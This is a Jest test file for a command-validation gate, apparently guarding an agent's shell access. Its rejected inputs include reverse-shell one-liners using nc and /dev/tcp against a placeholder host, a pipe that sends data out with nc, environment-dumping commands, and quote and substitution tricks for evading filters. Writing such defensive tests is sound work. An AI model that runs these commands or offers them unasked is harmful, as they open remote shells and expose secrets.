import { CommandGate } from '../../src/security/CommandGate';

describe('CommandGate', () => {
  it('allows normal safe commands', () => {
    expect(CommandGate.validate('npm run build')).toBe(true);
    expect(CommandGate.validate('jest --watch')).toBe(true);
  });

  it('blocks environment enumeration (TH-05)', () => {
    expect(CommandGate.validate('env')).toBe(false);
    expect(CommandGate.validate('printenv PATH')).toBe(false);
    expect(CommandGate.validate('Get-ChildItem Env:')).toBe(false);
  });

  it('blocks obvious shell injections (TH-07)', () => {
    expect(CommandGate.validate('nc -e /bin/sh 10.0.0.1 1234')).toBe(false);
    expect(CommandGate.validate('bash -i >& /dev/tcp/10.0.0.1/8080 0>&1')).toBe(false);
  });
});

// AUDIT-001/F-016 hardening: first-token env detection + metacharacter/quote rejection.
describe('CommandGate — audit hardening', () => {
  it('first-token env blocking does not break legit commands containing the words', () => {
    expect(CommandGate.validate('git config user.name')).toBe(true);
    expect(CommandGate.validate('npm run setup')).toBe(true);
    expect(CommandGate.validate('jest --env=node')).toBe(true);
  });

  it('blocks env dumps as first token', () => {
    expect(CommandGate.validate('set')).toBe(false);
    expect(CommandGate.validate('set PATH')).toBe(false);
    expect(CommandGate.validate('export SECRET')).toBe(false);
  });

  it('blocks substitution, chaining, redirection, and quote evasion', () => {
    expect(CommandGate.validate('echo $(printenv)')).toBe(false);
    expect(CommandGate.validate('echo `env`')).toBe(false);
    expect(CommandGate.validate('cmd1; env')).toBe(false);
    expect(CommandGate.validate('cat f | nc host 80')).toBe(false);
    expect(CommandGate.validate('e""nv')).toBe(false);
    expect(CommandGate.validate("'printenv'")).toBe(false);
  });
});
